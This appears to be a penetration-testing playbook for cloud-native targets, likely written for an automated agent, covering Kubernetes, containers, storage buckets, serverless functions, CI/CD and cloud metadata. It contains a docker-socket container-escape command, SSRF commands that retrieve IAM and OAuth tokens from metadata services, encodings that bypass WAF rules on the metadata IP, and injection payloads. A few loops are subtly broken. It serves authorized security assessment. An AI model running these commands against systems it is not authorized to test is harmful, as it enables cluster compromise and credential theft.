# Cloud-Native Security Testing Workflow

Assesses cloud-native infrastructure security including Kubernetes, containers, cloud storage, serverless functions, and CI/CD pipelines.

## Trigger Phrases
- "cloud security"
- "kubernetes testing"
- "container security"
- "cloud native"
- "cloud misconfiguration"
- "serverless security"
- "CI/CD security"

## Purpose
1. Detect cloud provider and cloud-native services in use
2. Test Kubernetes cluster security (RBAC, network policies, pod security, secrets)
3. Assess container security posture and escape vectors
4. Identify cloud storage misconfigurations (S3, Azure Blob, GCP Storage)
5. Test serverless function security
6. Evaluate CI/CD pipeline security

## Prerequisites
- Authorized security assessment
- Target application identified
- Recommended: Run UnderstandApplication first

---


---

## Step 2: Cloud Provider Detection

### 2.1 HTTP Header Analysis

Inspect response headers for cloud-provider fingerprints:

```bash
# Capture full response headers
curl -sI -D- "https://${TARGET}" -o /dev/null 2>&1 | tee "${engagement_dir}/testing/advanced/cloud-native/headers_raw.txt"

# Check for specific provider headers
curl -sI "https://${TARGET}" | grep -iE "x-amz|x-amzn|x-aws|server: AmazonS3|server: CloudFront"
curl -sI "https://${TARGET}" | grep -iE "x-ms-|x-azure|server: Microsoft|x-powered-by: ASP.NET"
curl -sI "https://${TARGET}" | grep -iE "x-goog|x-cloud-trace|server: Google|via.*google"
curl -sI "https://${TARGET}" | grep -iE "server: digitalocean|x-do-"
curl -sI "https://${TARGET}" | grep -iE "server: Cowboy|via.*vegur|heroku"
```

### 2.2 Provider Detection Matrix

| Provider      | DNS Patterns                                | HTTP Headers                        | Error Signatures                           |
|---------------|---------------------------------------------|-------------------------------------|--------------------------------------------|
| AWS           | `.amazonaws.com`, `.cloudfront.net`, `.elb.` | `x-amz-*`, `x-amzn-*`, `Server: AmazonS3` | `<Code>NoSuchBucket</Code>`, `AccessDenied` |
| Azure         | `.azurewebsites.net`, `.blob.core.windows.net`, `.cloudapp.azure.com` | `x-ms-*`, `x-azure-*` | `The specified resource does not exist`, `BlobNotFound` |
| GCP           | `.appspot.com`, `.run.app`, `.cloudfunctions.net`, `.storage.googleapis.com` | `x-goog-*`, `x-cloud-trace-context` | `NoSuchKey`, `BucketNotFoundException` |
| DigitalOcean  | `.digitaloceanspaces.com`, `.ondigitalocean.app` | `x-do-*`, `Server: DigitalOcean` | `NoSuchBucket` |
| Heroku        | `.herokuapp.com`                            | `Via: 1.1 vegur`, `Server: Cowboy`  | `no-such-app.herokuapp.com`               |

### 2.3 DNS CNAME Chain Analysis

```bash
# Follow CNAME chain to identify backend provider
dig +short CNAME "${TARGET}"
dig +trace "${TARGET}" | grep CNAME
host -t CNAME "${TARGET}"

# Full chain resolution
nslookup -type=CNAME "${TARGET}"

# Check for multiple subdomain patterns
for sub in www app api cdn static assets media; do
  echo "--- ${sub}.${TARGET} ---"
  dig +short CNAME "${sub}.${TARGET}"
done
```

### 2.4 IP Range Verification

```bash
# Resolve IP and check against published provider ranges
TARGET_IP=$(dig +short A "${TARGET}" | head -1)

# AWS - download and search published ranges
curl -s https://ip-ranges.amazonaws.com/ip-ranges.json | \
  python3 -c "import json,sys,ipaddress; data=json.load(sys.stdin); ip=ipaddress.ip_address('${TARGET_IP}'); [print(p['prefix'],p['service'],p['region']) for p in data['prefixes'] if ip in ipaddress.ip_network(p['prefix'])]"

# Azure - published ranges (download URL updates quarterly)
# https://www.microsoft.com/en-us/download/details.aspx?id=56519

# GCP
curl -s https://www.gstatic.com/ipranges/cloud.json | \
  python3 -c "import json,sys,ipaddress; data=json.load(sys.stdin); ip=ipaddress.ip_address('${TARGET_IP}'); [print(p['ipv4Prefix'],p.get('service',''),p.get('scope','')) for p in data['prefixes'] if 'ipv4Prefix' in p and ip in ipaddress.ip_network(p['ipv4Prefix'])]"
```

---

## Step 3: Kubernetes Security Testing

### 3.1 API Server Discovery & Anonymous Access

```bash
# Common API server ports
for port in 6443 8443 443 8080 10250; do
  echo "--- Port ${port} ---"
  curl -sk --connect-timeout 5 "https://${TARGET}:${port}/api/v1/" 2>/dev/null && echo "[\!] API accessible on port ${port}"
  curl -sk --connect-timeout 5 "https://${TARGET}:${port}/version" 2>/dev/null
done

# Test anonymous access to namespaces, pods, secrets
curl -sk "https://${TARGET}:6443/api/v1/namespaces"
curl -sk "https://${TARGET}:6443/api/v1/pods"
curl -sk "https://${TARGET}:6443/api/v1/secrets"
curl -sk "https://${TARGET}:6443/api/v1/configmaps"
curl -sk "https://${TARGET}:6443/api/v1/services"
curl -sk "https://${TARGET}:6443/apis/apps/v1/deployments"
curl -sk "https://${TARGET}:6443/api/v1/nodes"

# Check openapi spec for available endpoints
curl -sk "https://${TARGET}:6443/openapi/v2" | python3 -m json.tool | head -100
```

### 3.2 Kubernetes Dashboard Exposure

```bash
# Common dashboard paths and ports
for port in 8001 8443 443 30000-30100; do
  curl -sk --connect-timeout 3 "https://${TARGET}:${port}/api/v1/namespaces/kubernetes-dashboard/services/https:kubernetes-dashboard:/proxy/" 2>/dev/null | grep -q "dashboard" && echo "[\!] Dashboard found on port ${port}"
done

# Standard dashboard paths
for path in "/dashboard" "/api/v1/namespaces/kubernetes-dashboard/services/https:kubernetes-dashboard:/proxy/" "/api/v1/namespaces/kube-system/services/https:kubernetes-dashboard:/proxy/"; do
  STATUS=$(curl -sk -o /dev/null -w "%{http_code}" "https://${TARGET}:6443${path}")
  echo "${path} -> HTTP ${STATUS}"
done
```

### 3.3 etcd Exposure

```bash
# etcd default ports
curl -sk --connect-timeout 5 "https://${TARGET}:2379/version"
curl -sk --connect-timeout 5 "http://${TARGET}:2379/version"
curl -sk --connect-timeout 5 "https://${TARGET}:2380/version"

# Attempt to list keys (etcd v2 API)
curl -sk "http://${TARGET}:2379/v2/keys/?recursive=true" | head -200

# etcd v3 API via grpcurl if available
# grpcurl -plaintext ${TARGET}:2379 etcdserverpb.KV/Range
```

### 3.4 RBAC Analysis

When cluster access is available (e.g., via kubeconfig or token):

```bash
# Check current permissions
kubectl auth can-i --list
kubectl auth can-i --list --namespace kube-system

# Enumerate ClusterRoleBindings for overprivileged accounts
kubectl get clusterrolebindings -o json | python3 -c "
import json,sys
data = json.load(sys.stdin)
for item in data['items']:
  role = item['roleRef']['name']
  for subj in item.get('subjects', []):
    if role in ['cluster-admin','admin'] or subj.get('name') in ['system:anonymous','system:unauthenticated']:
      print(f\"[\!] {subj.get('kind')}/{subj.get('name')} -> {role}\")
"

# Check for default service account tokens with elevated privileges
kubectl get clusterrolebindings -o json | jq '.items[] | select(.subjects[]?.name == "default") | {name: .metadata.name, role: .roleRef.name}'

# Look for wildcard RBAC rules
kubectl get clusterroles -o json | jq '.items[] | select(.rules[]?.verbs[] == "*" or .rules[]?.resources[] == "*") | .metadata.name'
```

### 3.5 Pod Security Assessment

```bash
# Find privileged containers
kubectl get pods -A -o json | jq '.items[] | select(.spec.containers[].securityContext.privileged == true) | {namespace: .metadata.namespace, pod: .metadata.name}'

# Find containers running as root
kubectl get pods -A -o json | jq '.items[] | select(.spec.containers[].securityContext.runAsUser == 0 or .spec.containers[].securityContext.runAsUser == null) | {namespace: .metadata.namespace, pod: .metadata.name}'

# Find pods with hostNetwork
kubectl get pods -A -o json | jq '.items[] | select(.spec.hostNetwork == true) | {namespace: .metadata.namespace, pod: .metadata.name}'

# Find pods with hostPID or hostIPC
kubectl get pods -A -o json | jq '.items[] | select(.spec.hostPID == true or .spec.hostIPC == true) | {namespace: .metadata.namespace, pod: .metadata.name}'

# Find pods mounting sensitive host paths
kubectl get pods -A -o json | jq '.items[] | select(.spec.volumes[]?.hostPath.path | test("/var/run/docker.sock|/etc/shadow|/etc/kubernetes|/root")) | {namespace: .metadata.namespace, pod: .metadata.name, paths: [.spec.volumes[].hostPath.path // empty]}'
```

### 3.6 Network Policy Assessment

```bash
# Check for namespaces without NetworkPolicies
for ns in $(kubectl get namespaces -o jsonpath='{.items[*].metadata.name}'); do
  count=$(kubectl get networkpolicies -n "$ns" --no-headers 2>/dev/null | wc -l)
  if [ "$count" -eq 0 ]; then
    echo "[\!] No NetworkPolicy in namespace: $ns"
  fi
done

# List all network policies
kubectl get networkpolicies -A -o wide

# Check for default-deny policies
kubectl get networkpolicies -A -o json | jq '.items[] | select(.spec.podSelector == {} and (.spec.ingress == null or .spec.ingress == [])) | {namespace: .metadata.namespace, name: .metadata.name}'
```

### 3.7 Secrets Exposure

```bash
# Check for secrets exposed as environment variables (higher risk than volume mounts)
kubectl get pods -A -o json | jq '.items[] | {pod: .metadata.name, namespace: .metadata.namespace, env_secrets: [.spec.containers[].env[]? | select(.valueFrom.secretKeyRef) | .valueFrom.secretKeyRef.name]} | select(.env_secrets | length > 0)'

# List all secrets (metadata only)
kubectl get secrets -A --no-headers | awk '{print $1, $2, $3}'

# Check for secrets in non-sealed/non-encrypted form
kubectl get secrets -A -o json | jq '.items[] | select(.type \!= "kubernetes.io/service-account-token") | {namespace: .metadata.namespace, name: .metadata.name, type: .type, keys: (.data | keys)}'
```

### 3.8 Automated Kubernetes Security Tools

```bash
# kube-hunter - active network scan
kube-hunter --remote "${TARGET}" --active

# kubeaudit - cluster audit (requires kubeconfig)
kubeaudit all

# kube-bench - CIS benchmark (run inside cluster)
kube-bench run --targets master,node,etcd,policies
```

---

## Step 4: Container Security

### 4.1 Image Vulnerability Analysis

```bash
# Trivy - comprehensive vulnerability scan
trivy image --severity HIGH,CRITICAL "${IMAGE_NAME}"
trivy image --format json --output "${engagement_dir}/testing/advanced/cloud-native/trivy_${IMAGE_NAME//\//_}.json" "${IMAGE_NAME}"

# Grype - vulnerability scanner
grype "${IMAGE_NAME}" --only-fixed --output json > "${engagement_dir}/testing/advanced/cloud-native/grype_${IMAGE_NAME//\//_}.json"

# Docker Scout (Docker Desktop)
docker scout cves "${IMAGE_NAME}"
docker scout recommendations "${IMAGE_NAME}"

# List all images in cluster
kubectl get pods -A -o jsonpath='{range .items[*]}{range .spec.containers[*]}{.image}{"\n"}{end}{end}' | sort -u
```

### 4.2 Container Escape Vectors

Check each vector and document findings:

```bash
# Vector 1: Privileged containers
# Detection: already covered in Step 3.5
# Impact: full host access via /dev, mount host filesystem

# Vector 2: Docker socket mount
kubectl get pods -A -o json | jq '.items[] | select(.spec.volumes[]?.hostPath.path == "/var/run/docker.sock") | {namespace: .metadata.namespace, pod: .metadata.name}'
# Exploit (if authorized): docker -H unix:///var/run/docker.sock run -v /:/host -it alpine chroot /host

# Vector 3: SYS_ADMIN capability
kubectl get pods -A -o json | jq '.items[] | select(.spec.containers[].securityContext.capabilities.add[]? == "SYS_ADMIN") | {namespace: .metadata.namespace, pod: .metadata.name}'

# Vector 4: Sensitive host mounts
kubectl get pods -A -o json | jq '[.items[] | {pod: .metadata.name, ns: .metadata.namespace, mounts: [.spec.volumes[]? | select(.hostPath) | .hostPath.path]} | select(.mounts | length > 0)]'

# Vector 5: Host PID namespace
# Detection: covered in Step 3.5 (hostPID check)
# Impact: can see host processes, ptrace attacks

# Vector 6: Host network namespace
# Detection: covered in Step 3.5 (hostNetwork check)
# Impact: sniff host traffic, access localhost services
```

### 4.3 Container Registry Security

```bash
# Check for unauthenticated Docker Registry v2 API
for port in 5000 443 8080; do
  # Check API availability
  STATUS=$(curl -sk -o /dev/null -w "%{http_code}" "https://${TARGET}:${port}/v2/")
  echo "Registry on port ${port}: HTTP ${STATUS}"

  if [ "$STATUS" -eq 200 ]; then
    echo "[\!] Unauthenticated registry access on port ${port}"

    # List repositories
    curl -sk "https://${TARGET}:${port}/v2/_catalog" | python3 -m json.tool

    # For each repo, list tags
    for repo in $(curl -sk "https://${TARGET}:${port}/v2/_catalog" | python3 -c "import json,sys; [print(r) for r in json.load(sys.stdin).get('repositories',[])]"); do
      echo "Tags for ${repo}:"
      curl -sk "https://${TARGET}:${port}/v2/${repo}/tags/list" | python3 -m json.tool
    done
  fi
done

# Check Harbor registry
curl -sk "https://${TARGET}/api/v2.0/projects" | python3 -m json.tool
```

---

## Step 5: Cloud Storage Misconfiguration

### 5.1 AWS S3

```bash
# Enumerate buckets from target domain
cloud_enum -k "${TARGET_DOMAIN}" -l "${engagement_dir}/testing/advanced/cloud-native/cloud_enum_results.txt"

# Test specific bucket ACL
BUCKET="target-bucket-name"
aws s3api get-bucket-acl --bucket "${BUCKET}" --no-sign-request 2>&1
aws s3api get-bucket-policy --bucket "${BUCKET}" --no-sign-request 2>&1

# List bucket contents (unauthenticated)
aws s3 ls "s3://${BUCKET}" --no-sign-request 2>&1

# Test write access (create and immediately remove a harmless test file)
echo "security-test" > /tmp/security_test_canary.txt
aws s3 cp /tmp/security_test_canary.txt "s3://${BUCKET}/security_test_canary_DELETE_ME.txt" --no-sign-request 2>&1
# IMMEDIATE CLEANUP
aws s3 rm "s3://${BUCKET}/security_test_canary_DELETE_ME.txt" --no-sign-request 2>&1
rm /tmp/security_test_canary.txt

# Check for public access block settings
aws s3api get-public-access-block --bucket "${BUCKET}" --no-sign-request 2>&1

# Alternative: direct HTTP access
curl -s "https://${BUCKET}.s3.amazonaws.com/" | head -100
curl -s "https://s3.amazonaws.com/${BUCKET}/" | head -100
```

### 5.2 Azure Blob Storage

```bash
# Test anonymous container access
ACCOUNT="targetaccount"
for container in assets backup backups data files logs media public static uploads www; do
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" "https://${ACCOUNT}.blob.core.windows.net/${container}?restype=container&comp=list")
  if [ "$STATUS" -eq 200 ]; then
    echo "[\!] Public container: ${container}"
    curl -s "https://${ACCOUNT}.blob.core.windows.net/${container}?restype=container&comp=list" | head -200
  fi
done

# Enumerate storage accounts from domain
for prefix in "" "storage" "data" "backup" "files" "assets"; do
  GUESS="${prefix}${TARGET_DOMAIN%%.*}"
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" "https://${GUESS}.blob.core.windows.net/?comp=list")
  echo "${GUESS}.blob.core.windows.net -> HTTP ${STATUS}"
done
```

### 5.3 GCP Cloud Storage

```bash
# Test public bucket access
BUCKET="target-bucket"
curl -s "https://storage.googleapis.com/${BUCKET}/" | head -100
curl -s "https://storage.googleapis.com/storage/v1/b/${BUCKET}/o" | python3 -m json.tool

# Enumerate common bucket names
for prefix in "${TARGET_DOMAIN%%.*}" "${TARGET_DOMAIN%%.*}-backup" "${TARGET_DOMAIN%%.*}-data" "${TARGET_DOMAIN%%.*}-staging" "${TARGET_DOMAIN%%.*}-prod"; do
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" "https://storage.googleapis.com/${prefix}/")
  echo "${prefix} -> HTTP ${STATUS}"
done
```

### 5.4 Sensitive Data Checks

Look for these file patterns in any accessible storage:

```bash
# Sensitive file patterns to search for in accessible buckets
SENSITIVE_PATTERNS=(
  "*.sql" "*.bak" "*.dump" "*.gz" "*.tar"        # Backups
  "*.env" "*.config" "*.cfg" "*.ini" "*.yaml"     # Configuration
  "*.pem" "*.key" "*.p12" "*.pfx" "*.jks"         # Credentials/certs
  "*.csv" "*.xlsx" "*.json"                        # Potential PII/data
  "id_rsa" "id_ed25519" ".htpasswd" "shadow"       # Secrets
  "terraform.tfstate" "*.tfvars"                   # IaC state
)

# For each accessible bucket, list and grep for sensitive files
# (adapt command per provider - example for S3)
aws s3 ls "s3://${BUCKET}" --recursive --no-sign-request 2>/dev/null | \
  grep -iE "\.(sql|bak|dump|env|config|pem|key|p12|csv|tfstate|tfvars)$"
```

---

## Step 6: Serverless Function Testing

### 6.1 Endpoint Discovery

```bash
# AWS API Gateway patterns
for prefix in "" "api" "prod" "dev" "staging" "v1" "v2"; do
  # REST API
  curl -s -o /dev/null -w "%{http_code} %{url_effective}\n" "https://${prefix}.execute-api.us-east-1.amazonaws.com/"
  curl -s -o /dev/null -w "%{http_code} %{url_effective}\n" "https://${prefix}.execute-api.us-west-2.amazonaws.com/"
done

# Azure Functions patterns
curl -s -o /dev/null -w "%{http_code}\n" "https://${TARGET_DOMAIN%%.*}.azurewebsites.net/api/"
curl -s -o /dev/null -w "%{http_code}\n" "https://${TARGET_DOMAIN%%.*}-func.azurewebsites.net/api/"

# GCP Cloud Functions / Cloud Run
curl -s -o /dev/null -w "%{http_code}\n" "https://us-central1-${TARGET_DOMAIN%%.*}.cloudfunctions.net/"
curl -s -o /dev/null -w "%{http_code}\n" "https://${TARGET_DOMAIN%%.*}-abcdef-uc.a.run.app/"
```

### 6.2 Authentication Testing

```bash
# Test without authentication
curl -sv "https://${FUNCTION_URL}" 2>&1 | grep -E "HTTP/|WWW-Authenticate|x-amzn-errortype"

# Test with empty/invalid tokens
curl -s -H "Authorization: Bearer invalid" "https://${FUNCTION_URL}"
curl -s -H "x-api-key: invalid" "https://${FUNCTION_URL}"
curl -s -H "x-functions-key: invalid" "https://${FUNCTION_URL}"

# Test CORS for overly permissive configuration
curl -s -H "Origin: https://evil.com" -I "https://${FUNCTION_URL}" | grep -i "access-control"
```

### 6.3 Event Injection

```bash
# Prototype pollution via JSON body
curl -s -X POST "https://${FUNCTION_URL}" \
  -H "Content-Type: application/json" \
  -d '{"__proto__": {"isAdmin": true}, "constructor": {"prototype": {"isAdmin": true}}}'

# Oversized payload (test Lambda 6MB / Azure 100MB limits)
python3 -c "print('{\"data\":\"' + 'A'*7000000 + '\"}')" | \
  curl -s -X POST "https://${FUNCTION_URL}" -H "Content-Type: application/json" -d @- -o /dev/null -w "%{http_code} %{size_download}"

# Type confusion
curl -s -X POST "https://${FUNCTION_URL}" \
  -H "Content-Type: application/json" \
  -d '{"id": {"$gt": ""}, "amount": [1,2,3], "admin": true}'
```

### 6.4 Environment Variable Exposure

```bash
# Common debug/error endpoints that may leak env vars
for path in "/_debug" "/debug" "/env" "/_env" "/info" "/health" "/status" "/.env" "/actuator/env" "/api/debug" "/trace"; do
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" "https://${FUNCTION_URL}${path}")
  if [ "$STATUS" -ne 404 ] && [ "$STATUS" -ne 000 ]; then
    echo "[\!] ${path} -> HTTP ${STATUS}"
    curl -s "https://${FUNCTION_URL}${path}" | head -50
  fi
done

# Trigger verbose error for env leak
curl -s -X POST "https://${FUNCTION_URL}" \
  -H "Content-Type: application/json" -d 'INVALID_JSON{{{' 2>&1 | grep -iE "AWS_|AZURE_|GOOGLE_|DATABASE_|SECRET_|API_KEY|TOKEN"
```

---

## Step 7: CI/CD Pipeline Security

### 7.1 Exposed Interfaces

```bash
# Jenkins
for path in "/" "/script" "/asynchPeople/" "/systemInfo" "/manage" "/configureSecurity"; do
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" "https://${TARGET}:8080${path}")
  echo "Jenkins ${path} -> HTTP ${STATUS}"
done

# GitLab CI
curl -s "https://${TARGET}/-/ci/lint" -o /dev/null -w "%{http_code}"
curl -s "https://${TARGET}/api/v4/projects?visibility=public" | python3 -m json.tool | head -50

# GitHub Actions (via API)
curl -s "https://api.github.com/repos/${ORG}/${REPO}/actions/runs" | python3 -m json.tool | head -50

# TeamCity
curl -s "https://${TARGET}/app/rest/server" -o /dev/null -w "%{http_code}"
curl -s "https://${TARGET}/guestAuth/app/rest/buildTypes" | head -50

# Argo CD
curl -sk "https://${TARGET}/api/v1/applications" -o /dev/null -w "%{http_code}"
```

### 7.2 Build Artifact Exposure

```bash
# Jenkins workspace and artifact access
curl -s "https://${TARGET}:8080/job/${JOB_NAME}/ws/" | grep -oE 'href="[^"]*"'
curl -s "https://${TARGET}:8080/job/${JOB_NAME}/lastSuccessfulBuild/artifact/"

# GitLab artifacts
curl -s "https://${TARGET}/api/v4/projects/${PROJECT_ID}/jobs/artifacts/main/download?job=build" -o /dev/null -w "%{http_code}"

# Common artifact storage paths
for path in "/artifacts" "/builds" "/output" "/dist" "/release"; do
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" "https://${TARGET}${path}/")
  echo "${path} -> HTTP ${STATUS}"
done
```

### 7.3 Pipeline Configuration Exposure

```bash
# GitHub Actions workflow files (public repos)
curl -s "https://api.github.com/repos/${ORG}/${REPO}/contents/.github/workflows" | python3 -c "
import json,sys
files = json.load(sys.stdin)
if isinstance(files, list):
  for f in files:
    print(f['name'], f['download_url'])
"

# Jenkinsfile exposure
for path in "/Jenkinsfile" "/jenkins/Jenkinsfile" "/ci/Jenkinsfile"; do
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" "https://${TARGET}${path}")
  echo "${path} -> HTTP ${STATUS}"
done

# GitLab CI config
curl -s "https://${TARGET}/raw/main/.gitlab-ci.yml" -o /dev/null -w "%{http_code}"

# Check for secrets in pipeline configs
# (Review downloaded configs for hardcoded secrets, tokens, passwords)
```

---

## Step 8: Cloud IAM & Metadata

### 8.1 SSRF to Metadata Endpoints

Test from any input that makes server-side requests (URL parameters, webhooks, PDF generators, etc.):

```bash
# AWS IMDSv1 (no authentication required)
curl -s "http://169.254.169.254/latest/meta-data/"
curl -s "http://169.254.169.254/latest/meta-data/iam/security-credentials/"
ROLE=$(curl -s "http://169.254.169.254/latest/meta-data/iam/security-credentials/")
curl -s "http://169.254.169.254/latest/meta-data/iam/security-credentials/${ROLE}"
curl -s "http://169.254.169.254/latest/user-data"

# AWS IMDSv2 (token required - test if IMDSv1 is disabled)
TOKEN=$(curl -s -X PUT "http://169.254.169.254/latest/api/token" -H "X-aws-ec2-metadata-token-ttl-seconds: 21600")
curl -s -H "X-aws-ec2-metadata-token: ${TOKEN}" "http://169.254.169.254/latest/meta-data/"
curl -s -H "X-aws-ec2-metadata-token: ${TOKEN}" "http://169.254.169.254/latest/meta-data/iam/security-credentials/"

# Azure IMDS
curl -s -H "Metadata: true" "http://169.254.169.254/metadata/instance?api-version=2021-02-01" | python3 -m json.tool
curl -s -H "Metadata: true" "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/" | python3 -m json.tool
curl -s -H "Metadata: true" "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://vault.azure.net" | python3 -m json.tool

# GCP Metadata
curl -s -H "Metadata-Flavor: Google" "http://169.254.169.254/computeMetadata/v1/"
curl -s -H "Metadata-Flavor: Google" "http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token"
curl -s -H "Metadata-Flavor: Google" "http://169.254.169.254/computeMetadata/v1/project/attributes/"
curl -s -H "Metadata-Flavor: Google" "http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/email"

# Alternate metadata IP (bypass WAF rules on 169.254.169.254)
# Decimal: http://2852039166/
# Hex: http://0xa9fea9fe/
# Octal: http://0251.0376.0251.0376/
# IPv6: http://[::ffff:169.254.169.254]/
```

### 8.2 Escalation Path Documentation

After obtaining metadata credentials, document the escalation path:

```
1. SSRF access to metadata endpoint
2. Retrieved IAM role credentials (AccessKeyId, SecretAccessKey, Token)
3. AUTHORIZATION CHECK: Confirm with engagement lead before using credentials
4. Enumerate permissions: aws sts get-caller-identity
5. Enumerate IAM policies: aws iam list-attached-role-policies --role-name ${ROLE}
6. Check for privilege escalation paths (iam:PassRole, sts:AssumeRole, etc.)
```

### 8.3 Authorization Gate

**STOP** before using any credentials obtained from metadata services:
- Document what was retrieved
- Confirm scope of authorization with the engagement lead
- Only proceed with credential use if explicitly authorized
- Log all actions taken with retrieved credentials

---

## Integration Notes

- All output saves to `{engagement_dir}/testing/advanced/cloud-native/` as created by RunAssessment
- Subdirectory structure:
  - `cloud-native/provider-detection/`
  - `cloud-native/kubernetes/`
  - `cloud-native/containers/`
  - `cloud-native/storage/`
  - `cloud-native/serverless/`
  - `cloud-native/cicd/`
  - `cloud-native/metadata/`
- Reference material: See [CloudNativeReference.md](../CloudNativeReference.md) for detection matrices, CIS benchmarks, default credentials, and tool installation
- Coordinate with RunAssessment for overall engagement tracking
- Findings feed into the final report via the reporting workflow
